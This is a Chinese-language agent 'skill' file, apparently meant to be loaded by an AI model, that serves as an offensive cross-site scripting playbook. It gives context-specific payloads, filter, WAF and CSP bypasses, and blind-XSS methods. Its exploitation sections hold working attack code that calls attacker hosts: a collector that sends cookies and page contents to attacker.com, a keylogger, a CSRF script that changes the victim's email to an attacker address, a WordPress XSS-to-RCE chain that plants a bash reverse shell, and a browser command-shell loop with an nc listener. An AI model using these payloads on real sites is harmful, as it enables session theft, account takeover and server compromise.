---
name: xss-cross-site-scripting
description: >-
  XSS——用户可控内容到达 HTML 时用。
category: web
layer: technique
tags: [technique, web, xss, site, scripting]
---

# 技能：跨站脚本（XSS）— 专家攻击剧本

> **AI 加载指令**：本技能涵盖非显而易见的 XSS 技术、特定上下文的 payload 选择、WAF 绕过、CSP 绕过与利用后操作。假定读者已经知道 `<script>alert(1)</script>` —— 本文件只涵盖基础模型通常遗漏的内容。真实世界 CVE 案例、HttpOnly 绕过策略、XS-Leaks 侧信道与会话固定攻击，请加载配套文件 [SCENARIOS.md](./SCENARIOS.md)。

## 0. 相关路由

### 扩展场景

在需要以下内容时也加载 [SCENARIOS.md](./SCENARIOS.md)：
- Django 调试页面 XSS（CVE-2017-12794）— 重复键错误 → 未转义异常 → XSS
- 面向遗留 IE 环境的 UTF-7 XSS（`+ADw-script+AD4-`）
- HttpOnly 绕过方法论 —— 代理浏览器、会话劫持、CSRF-via-XSS
- XS-Leaks 侧信道攻击 —— 时间侧信道、缓存探测、`performance.now()` 测量
- 通过 XSS 实现会话固定 —— 在受害者登录前预设 session ID
- 用于 CSP 受限环境的 DOM clobbering 技术

### 高级技巧

在需要以下内容时也加载 [ADVANCED_XSS_TRICKS.md](./ADVANCED_XSS_TRICKS.md)：
- mXSS / DOMPurify 绕过 — 命名空间混淆、`<noscript>` 解析差异、表单/表格重构
- DOM Clobbering — 通过 `id`/`name` 覆盖属性、HTMLCollection、深层属性链
- 现代框架 XSS — React `dangerouslySetInnerHTML`、Vue `v-html`、Angular `bypassSecurityTrust*`、Next.js SSR
- Trusted Types 绕过 — 默认策略滥用、非 TT sink、策略透传
- Service Worker XSS 持久化 — 恶意 SW 注册、fetch 拦截、补丁后存活
- PDF/SVG/MathML XSS 向量、多语言（polyglot）payload、浏览器特有技巧
- XS-Leaks 与侧信道 — 时间侧信道、frame 计数、缓存探测、错误事件侧信道

在大规模喷洒 payload 之前，可先加载：

- [upload insecure files](../upload-insecure-files/SKILL.md) 当你需要完整的上传路径：验证、存储、预览与共享行为

### 快速上下文选择

| 上下文 | 首选 | 备选 |
|---|---|---|
| HTML body | `<svg onload=alert(1)>` | `<img src=1 onerror=alert(1)>` |
| 带引号的属性 | `" autofocus onfocus=alert(1)//` | `" onmouseover=alert(1)//` |
| JavaScript 字符串 | `'-alert(1)-'` | `'</script><svg onload=alert(1)>` |
| URL / href sink | `javascript:alert(1)` | `data:text/html,<svg onload=alert(1)>` |
| 类似 `title` 的标签体 | `</title><svg onload=alert(1)>` | `</textarea><svg onload=alert(1)>` |
| SVG / XML sink | `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>` | XHTML 命名空间 payload |

```html
<svg onload=alert(1)>
<img src=1 onerror=alert(1)>
" autofocus onfocus=alert(1)//
'</script><svg onload=alert(1)>
javascript:alert(1)
data:text/html,<svg onload=alert(1)>
```## 1. 注入上下文矩阵

在选择 payload **之前**先确定上下文。上下文判断错误 = 白白浪费尝试。

| 上下文 | 判断依据 | 闭合符 | Payload |
|---|---|---|---|
| HTML 标签之外 | `<b>INPUT</b>` | `<svg onload=` | `<svg onload=alert(1)>` |
| HTML 属性值 | `value="INPUT"` | `"` 闭合属性 | `"onmouseover=alert(1)//` |
| 内联属性，无标签闭合 | 带引号，`>` 被剥离 | 事件注入 | `"autofocus onfocus=alert(1)//` |
| 块级标签（title/script/textarea） | `<title>INPUT</title>` | 先闭合标签 | `</title><svg onload=alert(1)>` |
| href / src / data / action | 链接或表单 | 协议 | `javascript:alert(1)` |
| JS 字符串（单引号） | `var x='INPUT'` | 打破字符串 | `'-alert(1)-'` 或 `'-alert(1)//` |
| 带转义的 JS 字符串 | 反斜杠转义 | 双重转义 | `\'-alert(1)//` |
| JS 逻辑块 | 位于 if/函数内部 | 闭合 + 注入 | `'}alert(1);{'` |
| 页面上任意位置的 JS | `<script>...INPUT` | 打断 script | `</script><svg onload=alert(1)>` |
| XML 页面（`text/xml`） | XML content-type | XML 命名空间 | `<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>` |
## 2. 多重反射攻击

当输入在同一页面的**多处**反射时 —— 单个 payload 可在所有位置触发：

```html
<!-- 双重反射 -->
'onload=alert(1)><svg/1='
'>alert(1)</script><script/1='
*/alert(1)</script><script>/*

<!-- 三重反射 -->
*/alert(1)">'onload="/*<svg/1='
`-alert(1)">'onload="`<svg/1='
*/</script>'>alert(1)/*<script/1='

<!-- 两个独立输入（p= 和 q=） -->
p=<svg/1='&q='onload=alert(1)>
```## 3. 高级注入向量

### DOM 插入注入（反射位于 DOM 而非源码中）

通过 `.innerHTML`、`document.write`、jQuery `.html()` 插入的输入：
```html
<img src=1 onerror=alert(1)>
<iframe src=javascript:alert(1)>
```
对于由 URL 控制资源插入的情况：
```html
data:text/html,<img src=1 onerror=alert(1)>
data:text/html,<iframe src=javascript:alert(1)>
```

### PHP_SELF 路径注入

当 URL 本身被反射到表单 `action` 中时：
```
https://target.com/page.php/"><svg onload=alert(1)>?param=val
```
在 `.php` 与 `?` 之间注入，并使用前导 `/`。

### 文件上传 XSS

**文件名注入**（当文件名被反射时）：
```
"><svg onload=alert(1)>.gif
```

**SVG 上传**（通过接受 SVG 的图片上传实现存储型 XSS）：
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>
```

**元数据注入**（当 EXIF 被反射时）：
```bash
exiftool -Artist='"><svg onload=alert(1)>' photo.jpeg
```

### postMessage XSS（无 origin 检查）

当页面存在 `window.addEventListener('message', ...)` 但不校验 origin 时：
```html
<iframe src="TARGET_URL" onload="frames[0].postMessage('INJECTION','*')">
```

### postMessage Origin 绕过

当确实检查了 origin，但使用 `.includes()` 或前缀匹配时：
```
http://facebook.com.ATTACKER.com/crosspwn.php?target=//victim.com/page&msg=<script>alert(1)</script>
```
攻击者控制 `facebook.com.ATTACKER.com` 子域名。

### 基于 XML 的 XSS

响应为 `text/xml` 或 `application/xml`：
```html
<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>
<x:script xmlns:x="http://www.w3.org/1999/xhtml" src="//attacker.com/1.js"/>
```

### 无需闭合标签的脚本注入

当页面后面确实存在 `</script>` 标签时：
```html
<script src=data:,alert(1)>
<script src=//attacker.com/1.js>
```## 4. CSP 绕过技术

### JSONP 端点绕过（白名单域名上存在 JSONP）

```html
<script src="https://www.google.com/complete/search?client=chrome&jsonp=alert(1);">
</script>
```

### AngularJS CDN 绕过（白名单包含 `ajax.googleapis.com`）

```html
<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.6.0/angular.min.js"></script>
<x ng-app ng-csp>{{constructor.constructor('alert(1)')()}}</x>
```

### Angular 表达式（服务端编码 HTML 但 AngularJS 会求值）

当页面上 `{{1+1}}` 求值为 `2` 时 —— 典型的 CSTI 特征：
```javascript
// Angular 1.x 沙箱逃逸：
{{constructor.constructor('alert(1)')()}}

// Angular 1.5.x:
{{x = {'y':''.constructor.prototype}; x['y'].charAt=[].join;$eval('x=alert(1)');}}
```

### base-uri 注入（CSP 未限制 base-uri）

```html
<base href="https://attacker.com/">
```
相对的 `<script src=...>` 会从攻击者的服务器加载。

### 基于 DOM 的悬空标记（Dangling Markup）

当 CSP 阻止 script 但允许 `img` 时：
```html
<img src='https://attacker.com/log?
```
把后续页面内容泄露给攻击者。
## 5. 过滤与 WAF 绕过

### 参数名攻击（WAF 检查值而不检查名字）

当参数名被反射时（例如在 JSON 输出中）：
```
?"></script><base%20c%3D=href%3Dhttps:\mysite>
```
payload 是**参数名**，而不是值。

### 编码链

```
%253C  → 双重编码的 <
%26lt; → HTML 实体双重编码
<%00h2 → 空字节注入
%0d%0a → 标签内的 CRLF
```
测试顺序：反射 → 编码行为 → 识别过滤逻辑 → 变形。

### 标签变形（黑名单绕过）

```html
<ScRipt>  ← 大小写变化
</script/x>  ← 尾部垃圾字符
<script  ← 不完整（依赖后面的 >）
<%00iframe  ← 空字节
<svg/onload=  ← 用斜杠代替空格
```

### 分片注入（strip-tags 绕过）

过滤器会剥离 `<x>...</x>`：
```
"o<x>nmouseover=alert<x>(1)//
"autof<x>ocus o<x>nfocus=alert<x>(1)//
```

### 不带事件处理器的向量

```html
<form action=javascript:alert(1)><input type=submit>
<form><button formaction=javascript:alert(1)>click
<isindex action=javascript:alert(1) type=submit value=click>
<object data=javascript:alert(1)>
<iframe srcdoc=<svg/o&#x6Eload&equals;alert&lpar;1)&gt;>
<math><brute href=javascript:alert(1)>click
```## 6. 二阶 XSS

**定义**：输入被存储（通常经过规范化/HTML 编码），随后被**取出**并插入 DOM 而未重新编码。

**经典触发 payload**（绕过即时 HTML 编码）：
```
&lt;svg/onload&equals;alert(1)&gt;
```
检查：个人资料字段、显示名称、论坛帖子 —— 任何数据被存储后又在另一上下文中重新渲染的位置（例如管理后台与用户侧页面）。

**存储型 → 管理后台上下文 XSS**：影响最大 —— 用精心构造的用户名注册，等待管理员查看用户列表。
## 7. 盲打 XSS 方法论

每一个**不会立即反射**的参数都应测试盲打 XSS：
- 联系表单、反馈字段
- User-agent / referer
- 注册字段
- 错误日志注入

**盲打 XSS 回连 payload**（远程 JS 文件方式）：
```html
"><script src=//attacker.com/bxss.js></script>
```

**最小化收集器**（托管在 `bxss.js`）：
```javascript
var d = document;
var msg = 'URL: '+d.URL+'\nCOOKIE: '+d.cookie+'\nDOM:\n'+d.documentElement.innerHTML;
fetch('https://attacker.com/collect?'+encodeURIComponent(msg));
```

使用 **XSS Hunter** 或类似的盲打 XSS 平台进行自动化收集。
## 8. XSS 利用链

### Cookie 窃取

```javascript
fetch('//attacker.com/?c='+document.cookie)
// 受 HttpOnly 保护的 cookie → 无法通过 JS 窃取，需要改用 CSRF 或会话固定
```

### 键盘记录器

```javascript
document.onkeypress = function(e) {
    fetch('//attacker.com/k?k='+encodeURIComponent(e.key));
}
```

### 通过 XSS 实现 CSRF（绕过 CSRF 防护，从 DOM 读取 CSRF token）

```javascript
var r = new XMLHttpRequest();
r.open('GET', '/account/settings', false);
r.send();
var token = /csrf_token['":\s]+([^'"<\s]+)/.exec(r.responseText)[1];
var f = new XMLHttpRequest();
f.open('POST', '/account/email/change', true);
f.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
f.send('email=attacker@evil.com&csrf='+token);
```

### WordPress XSS → RCE（管理员会话 + Hello Dolly 插件）：

```javascript
p = '/wp-admin/plugin-editor.php?';
q = 'file=hello.php';
s = '<?=`bash -i >& /dev/tcp/ATTACKER/4444 0>&1`;?>';
a = new XMLHttpRequest();
a.open('GET', p+q, 0); a.send();
$ = '_wpnonce=' + /nonce" value="([^"]*?)"/.exec(a.responseText)[1] +
    '&newcontent=' + encodeURIComponent(s) + '&action=update&' + q;
b = new XMLHttpRequest();
b.open('POST', p+q, 1);
b.setRequestHeader('Content-Type', 'application/x-www-form-urlencoded');
b.send($);
b.onreadystatechange = function(){ if(this.readyState==4) fetch('/wp-content/plugins/hello.php'); }
```

### 浏览器远程控制（JS 命令 shell）

```javascript
// 注入受害者端：
setInterval(function(){
    with(document)body.appendChild(createElement('script')).src='//ATTACKER:5855'
},100)
```
```bash
# 攻击者监听端：
while :; do printf "j$ "; read c; echo $c | nc -lp 5855 >/dev/null; done
```## 9. 决策树

```
测试 XSS 入口点
├── 输入是否在响应中反射？
│   ├── 是 → 确定上下文（HTML / JS / 属性 / URL）
│   │       → 选择适合该上下文的 payload
│   │       → 若被拦截 → 检查过滤行为
│   │       │   → 尝试编码、大小写变形、分片
│   │       │   → 检查参数名是否被反射（WAF 盲区）
│   │       └── 成功 → 升级利用（窃取 cookie / CSRF / RCE）
│   └── 否 → 是否被存储？ → 注入盲打 XSS payload
│            是否在 DOM 中？ → 检查 JS 源码中的不安全 sink
│                            （innerHTML、eval、document.write、location.href）
└── 是否存在 CSP？
    ├── 检查白名单域名上是否有 JSONP 端点
    ├── 检查 CDN 白名单中是否有 AngularJS
    ├── 检查是否缺少 base-uri → <base> 注入
    └── 检查 unsafe-eval 或 unsafe-inline 例外
```## 10. XSS 测试流程（ZSEANO 方法）

1. **步骤 1** — 测试无害标签：`<h2>`、`<img>`、`<table>` —— 是否被原样反射？
2. **步骤 2** — 测试不完整标签：`<iframe src=//attacker.com/c=`（无闭合 `>`）
3. **步骤 3** — 编码探测：`<%00h2`、`%0d`、`%0a`、`%09`、`%253C`
4. **步骤 4** — 如果过滤 `<script>` 和 `onerror` 但不过滤 `<script `（不带闭合）：`<script src=//attacker.com?c=`
5. **步骤 5** — 黑名单检查：`<svg>` 是否可用？`<ScRiPt>` 是否可用？
6. 注意：**同样的过滤器很可能存在于其他地方** —— 如果他们在搜索中过滤 `<script>`，是否在文件上传文件名中过滤？在个人简介中呢？

**关键洞察**：过滤器的存在 = 漏洞存在，开发者曾试图修补。沿着这条线索追查整个应用。
